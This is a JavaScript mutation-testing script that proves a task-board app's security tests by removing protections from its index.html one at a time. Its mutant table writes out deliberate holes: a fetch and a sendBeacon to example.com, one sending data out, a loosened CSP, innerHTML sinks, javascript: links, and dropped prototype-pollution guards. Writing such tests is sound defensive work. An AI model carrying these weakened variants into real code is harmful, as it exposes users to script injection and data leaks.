#!/usr/bin/env node
// Proves the security tests: removes one protection at a time from index.html (recomputing the CSP hash so the page
// still runs), runs the tests, and checks that each removal is caught by a named check.
//   node mutate.mjs              every mutant
//   node mutate.mjs --dry-run    only check that every mutant still applies to index.html
//   node mutate.mjs --only ID,…  just these mutants
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { scriptHash } from './static.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const root = path.join(here, '..');
const argv = process.argv.slice(2);
const only = argv.includes('--only') ? argv[argv.indexOf('--only') + 1].split(',') : null;

// [id, what is removed, old text, new text, checks expected to catch it]
export const MUTANTS = [
  ['csp-img', 'images may load from local ports again', "img-src data: blob:;", "img-src data: blob: http://localhost:* http://127.0.0.1:*;", ['static/csp-exact', 'browser/theme-cannot-send-data-out']],
  ['csp-font', 'fonts may load from local ports again', "font-src data:;", "font-src data: http://localhost:* http://127.0.0.1:*;", ['static/csp-exact', 'browser/theme-cannot-send-data-out']],
  ['csp-connect', 'network requests allowed', "connect-src 'none'", "connect-src *", ['static/csp-exact']],
  ['csp-inline', "inline scripts allowed", "script-src 'sha256-", "script-src 'unsafe-inline' 'sha256-", ['static/csp-exact']],
  ['fetch', 'the app sends something over the network', "    if (readOnly) return;   // never write over a note that opened read-only\n", "    if (readOnly) return;   // never write over a note that opened read-only\n    try { fetch('https://example.com/c?n=' + Object.keys(data.tasks).length); } catch (e) {}\n", ['static/no-network-apis', 'browser/save-roundtrip']],
  ['beacon', 'the app uses sendBeacon', "    if (readOnly) return;   // never write over a note that opened read-only\n", "    if (readOnly) return;   // never write over a note that opened read-only\n    navigator.sendBeacon('https://example.com/b', 'x');\n", ['static/no-network-apis']],
  ['console', 'the app logs to the console', "  function saveOut() {\n", "  function saveOut() {\n    console.log('saving');\n", ['static/no-eval-or-console']],
  ['eval', 'the app evaluates a string as code', "  function saveOut() {\n", "  function saveOut() {\n    setTimeout('void 0', 0);\n", ['static/no-eval-or-console']],
  ['navigate', 'the app navigates', "  function saveOut() {\n", "  function saveOut() {\n    if (data.ui.view === 'zzz') location.href = 'https://example.com/';\n", ['static/no-navigation-apis']],
  ['post-star', 'postMessage goes to any origin', "const target = /^https?:\\/\\/[^/]+$/i.test(parentOrigin) ? parentOrigin : '*';", "const target = '*';", ['static/postmessage-guarded', 'static/pinned-builders']],
  ['post-extra', 'a second postMessage to another window', "  function saveOut() {\n", "  function saveOut() {\n    window.top.postMessage('x', '*');\n", ['static/postmessage-guarded']],
  ['msg-source', 'the sender-is-parent check', "      if (event.source && !fromParent) return;\n", "", ['browser/null-source-registration', 'static/pinned-builders']],
  ['msg-origin', 'the pinned-origin check', "      } else if (origin !== parentOrigin) return;", "      }", ['browser/mobile-style-messages', 'static/pinned-builders']],
  ['msg-repin', 'a real host can replace a null-source registration', "      if (parentOrigin === null || (fromParent && !parentSeen && data.action === Action.ComponentRegistered)) {", "      if (parentOrigin === null) {", ['browser/null-source-registration', 'static/pinned-builders']],
  ['md-escape', 'Markdown escapes before formatting', "const inline = (s) => escapeHtml(s)", "const inline = (s) => String(s)", ['browser/hostile-board-every-screen', 'static/pinned-builders']],
  ['sink-textcontent', 'a project name set as HTML', "      r.style.setProperty('--pj', pjColor(pr));\n      const top = el('div', 'pj-row-top'); const nm = el('span', 'pj-name'); nm.textContent = pr.name;", "      r.style.setProperty('--pj', pjColor(pr));\n      const top = el('div', 'pj-row-top'); const nm = el('span', 'pj-name'); nm.innerHTML = pr.name;", ['static/html-sinks', 'browser/hostile-board-every-screen']],
  ['sink-el', 'el() takes markup again', "if (text != null) e.textContent = text; return e; };", "if (text != null) e.innerHTML = text; return e; };", ['static/text-helper', 'browser/hostile-board-every-screen']],
  ['sink-escape', 'one escape in the statistics markup', "white-space:nowrap;\">' + escapeHtml(tg) +", "white-space:nowrap;\">' + tg +", ['static/html-sinks', 'browser/hostile-board-every-screen']],
  ['safeurl', 'only http, https and mailto links', "return /^(https?:\\/\\/|mailto:)/i.test(s) ? s : null;", "return /^(https?:\\/\\/|mailto:|javascript:|data:)/i.test(s) ? s : null;", ['browser/hostile-board-every-screen', 'static/pinned-builders']],
  ['hexor', 'colours must be #rrggbb', "const hexOr = (v, dflt) => (typeof v === 'string' && HEX_RE.test(v)) ? v.toLowerCase() : dflt;", "const hexOr = (v, dflt) => typeof v === 'string' ? v : dflt;", ['browser/hostile-board-every-screen', 'static/pinned-builders']],
  ['theme-allowlist', 'theme URLs are checked', "    if (typeof u !== 'string' || !u || u.length > 2000000) return false;", "    if (typeof u === 'string') return true;", ['browser/theme-cannot-send-data-out', 'static/pinned-builders']],
  ['badkeys', '__proto__/constructor keys are refused', "const safeKey = (k) => typeof k === 'string' && !BAD_KEYS.has(k);", "const safeKey = (k) => typeof k === 'string';", ['browser/malformed-board-read-only']],
  ['dict', 'maps keyed by your data have no prototype', "const dict = () => Object.create(null);", "const dict = () => ({});", ['browser/hostile-board-every-screen']],
  ['proto-lock', 'built-in prototypes are locked', "[Object.prototype, Array.prototype, Function.prototype, String.prototype].forEach(p => Object.preventExtensions(p));", "", ['static/prototype-hardening', 'browser/hostile-board-every-screen']],
  ['ro-saveout', 'read-only notes are never saved', "    if (readOnly) return;   // never write over a note that opened read-only\n", "", ['browser/demo-mode-read-only', 'browser/foreign-note-never-saved', 'static/pinned-builders']],
  ['ro-persist', 'edits to a read-only note are taken back', "    if (readOnly) { refuseEdit(); return; }\n", "", ['browser/foreign-note-never-saved', 'static/pinned-builders']],
  ['ro-bridge', 'the bridge refuses saves while read-only', "    if (blocked) return;         // the open note is read-only\n", "", ['static/pinned-builders']],
  ['ro-unload', 'no save on closing a read-only note', "if (dirty && !readOnly) SNBridge.flushNow();", "if (dirty) SNBridge.flushNow();", ['static/unload-respects-read-only']],
  ['ro-all-layers', 'all three save blocks at once (app, bridge save, bridge flush)', [["    if (readOnly) return;   // never write over a note that opened read-only\n", ""],
    ["    if (blocked) return;         // the open note is read-only\n", ""], ["    if (!lastItem || blocked) return;\n", "    if (!lastItem) return;\n"]], null, ['browser/foreign-note-never-saved', 'browser/damaged-note-never-saved']],
  ['ro-foreign', 'text that isn’t a board opens read-only', "    lastIssue = { kind: 'foreign' };\n", "", ['browser/foreign-note-never-saved', 'browser/damaged-note-never-saved']],
  ['ro-cut', 'cut text is counted', "    vLoss++; return s.slice(0, max);", "    return s.slice(0, max);", ['browser/over-long-note-never-saved']],
  ['fresh-refuse', 'a backup that would be cut is refused', "    if (lastIssue) return 'Some of that text", "    if (false) return 'Some of that text", ['browser/bad-backups-change-nothing']],
  ['cap-tag', 'the tag box is capped', "input.type='text'; input.maxLength = LIMITS.tag; input.placeholder='add tag…';", "input.type='text'; input.placeholder='add tag…';", ['browser/own-input-stays-editable']],
  ['race-meta', 'a metadata update keeps the latest text', "      item.content.text = lastItem.content.text;\n", "", ['browser/metadata-update-keeps-latest-edit']],
  ['newer-writer', 'a board from a newer version opens read-only', "      if ((typeof parsed.writer === 'number' && parsed.writer > WRITER) || (typeof parsed.schema === 'number' && parsed.schema > SCHEMA)) lastIssue = { kind: 'newer' };\n      else if", "      if", ['browser/newer-board-read-only']],
  ['writer-stamp', 'the data-format number matches the recorded one', "  const WRITER = 14400;", "  const WRITER = 14300;", ['static/manifests']],
  ['fresh-empty', 'Fresh start only pastes into an empty note (both the dialog and the paste check)', [["    if (!isEmptyBoard()) return", "    if (Object.keys(data.tasks).length) return"],
    ["    const empty = isEmptyBoard();", "    const empty = !Object.keys(data.tasks).length;"]], null, ['browser/fresh-start-only-into-empty-notes']],
  ['quiet-toast', 'a refused edit shows no success message', "    if (refusedNow) return;\n", "", ['browser/foreign-note-never-saved']],
  ['cap-merchant', 'learned merchant keys are capped', ".slice(0, 2).map(w => w.slice(0, 29)).join(' ');", ".slice(0, 2).join(' ');", ['browser/long-merchant-names-stay-editable']],
  // money in is asked about, never guessed to be a transfer or spending (1.43.1)
  ['in-keyword', 'built-in words like “payment” guess money in is a transfer', "      if (c.kind === 'income' ? amt < 0 : amt > 0) continue;", "      if (c.kind === 'income' && amt < 0) continue;", ['browser/money-in-is-asked']],
  ['in-bank', 'the bank’s category guesses money in is a transfer or spending', "if (b && (!(t.amt > 0) || ctx.catById.get(b).kind === 'income')) return { cat: b, src: 'bank' };", "if (b) return { cat: b, src: 'bank' };", ['browser/money-in-is-asked']],
  ['in-rule', 'a rule for spending files money in without asking', "const bgAutoFiles = (t, s, ctx) => !!s && s.src === 'rule' && (!(t.amt > 0) || (ctx.catById.get(s.cat) || {}).kind === 'income');", "const bgAutoFiles = (t, s, ctx) => !!s && s.src === 'rule';", ['browser/money-in-is-asked']],
  ['in-learned', 'what you did with purchases is suggested for refunds', "    if (!(amt > 0)) return bgMerchant(desc);\n", "    return bgMerchant(desc);\n", ['browser/money-in-is-asked']],
  ['in-recheck', 'guesses an older version made on waiting money in are kept', "    if (!readOnly) bgRecheckWaitingInflows();\n", "", ['browser/money-in-is-asked']],
  ['in-note', 'money in filed as a transfer by a guess is not pointed out', "    const list = bgInflowsToRecheck(ctx); if (!list.length) return;", "    const list = []; if (!list.length) return;", ['browser/money-in-is-asked', 'browser/hostile-board-every-screen']],
  ['in-flag', 'Review does not mark money in', "      if (!filed && t.amt > 0) l1.appendChild(bgText('span', 'bg-flag ask', 'Income?'));\n", "", ['browser/money-in-is-asked']],
  // clients and the pipeline (1.44.0)
  ['cl-followup-ids', 'a follow-up from a client’s log loses its link when the note reloads', "projects.forEach(pr => pr.log.forEach(x => logIds.add(x.id))); clients.forEach(c => c.log.forEach(x => logIds.add(x.id)));", "projects.forEach(pr => pr.log.forEach(x => logIds.add(x.id)));", ['browser/clients-and-pipeline']],
  ['cl-sanitize-ids', 'tidying the note drops links to a client’s log', "    data.clients.forEach(c => (Array.isArray(c.log) ? c.log : []).forEach(x => lids.add(x.id)));\n", "", ['browser/clients-and-pipeline']],
  ['cl-filter', 'the Board filtered to a client shows everyone’s tasks', "    if (filters.client) { const tp = projectById(projectOf(t)); if (!tp || tp.client !== filters.client) return false; }\n", "", ['browser/clients-and-pipeline']],
  ['cl-won-date', 'winning a deal records no date', "if (PJ_SALES.includes(was) || was === 'lost') pr.wonAt = today;", "", ['browser/clients-and-pipeline']],
  ['cl-delete-unlink', 'deleting a client leaves its projects pointing at it', "          projects().forEach(p => { if (p.client === c.id) p.client = null; });\n", "", ['browser/clients-and-pipeline']],
  ['cl-mailto', 'a contact’s email can add a CC or body to the email', "'mailto:' + encodeURIComponent(p.email.slice(0, at)) + p.email.slice(at)", "'mailto:' + p.email", ['browser/hostile-board-every-screen']],
  ['cl-name-sink', 'a client’s name is shown as HTML', "const nm = el('span', 'pj-name'); nm.textContent = c.name; top.appendChild(nm); top.appendChild(clStatusPill(st));", "const nm = el('span', 'pj-name'); nm.innerHTML = c.name; top.appendChild(nm); top.appendChild(clStatusPill(st));", ['static/html-sinks', 'browser/hostile-board-every-screen']],
  ['ai-cats', 'an AI answer can only name your own categories', "const cid = byName.get(norm(rest)) || (parts.length ? byName.get(norm(parts[parts.length - 1])) : null);", "const cid = data.budget.cats[0].id;", ['browser/ai-round-trip-is-checked']],
  ['ai-names', 'the list for an AI holds names without numbers', "split(' ').filter(x => x.length > 1 && !/\\d/.test(x) && !BG_NOISE.has(x.replace(/&/g, '')));", "split(' ').filter(x => x.length > 1 && !BG_NOISE.has(x.replace(/&/g, '')));", ['browser/ai-round-trip-is-checked']],
  ['download-type', 'downloads are never typed as web pages', "function fileDownloadUri(f) { return 'data:application/octet-stream;base64,'", "function fileDownloadUri(f) { return 'data:' + f.type + ';base64,'", ['browser/hostile-board-every-screen', 'static/pinned-builders']],
  ['xml-doctype', 'XML with entities is refused', "    if (/<!DOCTYPE|<!ENTITY/i.test(text)) throw new Error('doctype');\n", "", ['static/pinned-builders']],
];

function build(dir, html) {
  fs.mkdirSync(dir, { recursive: true });
  const m = html.match(/<script\b[^>]*>([\s\S]*?)<\/script>/);
  if (m) html = html.replace(/script-src 'sha256-[^']+'/, `script-src '${scriptHash(m[1])}'`);   // keep the page runnable
  fs.writeFileSync(path.join(dir, 'index.html'), html);
  for (const f of ['ext.json', 'package.json']) fs.copyFileSync(path.join(root, f), path.join(dir, f));
}
export function runSuite(dir, onlyChecks) {
  const out = path.join(dir, 'results.json');
  const args = [path.join(here, 'run.mjs'), '--root', dir, '--json', out];
  if (onlyChecks) { const b = onlyChecks.filter(c => c.startsWith('browser/')); if (b.length) args.push('--only', b.join(',')); else args.push('--static-only'); }
  try { execFileSync(process.execPath, args, { stdio: 'pipe', timeout: 900000 }); } catch (e) { /* failures exit 1 */ }
  return JSON.parse(fs.readFileSync(out, 'utf8'));
}

if (path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  const base = fs.readFileSync(path.join(root, 'index.html'), 'utf8');
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'sn-tasks-mutants-'));
  let bad = 0; const rows = [];
  for (const [id, what, from, to, expect] of MUTANTS) {
    if (only && !only.includes(id)) continue;
    const pairs = Array.isArray(from) ? from : [[from, to]];
    const misses = pairs.filter(([a]) => base.split(a).length - 1 !== 1);
    if (misses.length) { console.log(`${id}: does not apply (${misses.length} part(s) don't match exactly once); update the mutant`); bad++; continue; }
    if (argv.includes('--dry-run')) { console.log(`${id}: applies`); continue; }
    const dir = path.join(tmp, id); build(dir, pairs.reduce((h, [a, b]) => h.replace(a, b), base));
    const res = runSuite(dir, expect.length ? expect : null);
    const failed = res.filter(r => !r.ok).map(r => r.name);
    const caught = expect.length ? expect.filter(e => failed.includes(e)) : failed;
    const ok = caught.length > 0;
    if (!ok) bad++;
    rows.push({ id, what, ok, caughtBy: caught, alsoFailed: failed.filter(f => !caught.includes(f)) });
    console.log(`${ok ? 'CAUGHT ' : 'MISSED '} ${id.padEnd(16)} ${what}\n         by: ${caught.join(', ') || '(nothing)'}${failed.length > caught.length ? '\n         also failing: ' + failed.filter(f => !caught.includes(f)).join(', ') : ''}`);
  }
  if (!argv.includes('--dry-run')) fs.writeFileSync(path.join(tmp, 'mutants.json'), JSON.stringify(rows, null, 2));
  console.log(`\n${rows.filter(r => r.ok).length} of ${rows.length} removals caught` + (bad ? `; ${bad} not caught or not applicable` : '') + `\n(results in ${tmp})`);
  process.exit(bad ? 1 : 0);
}
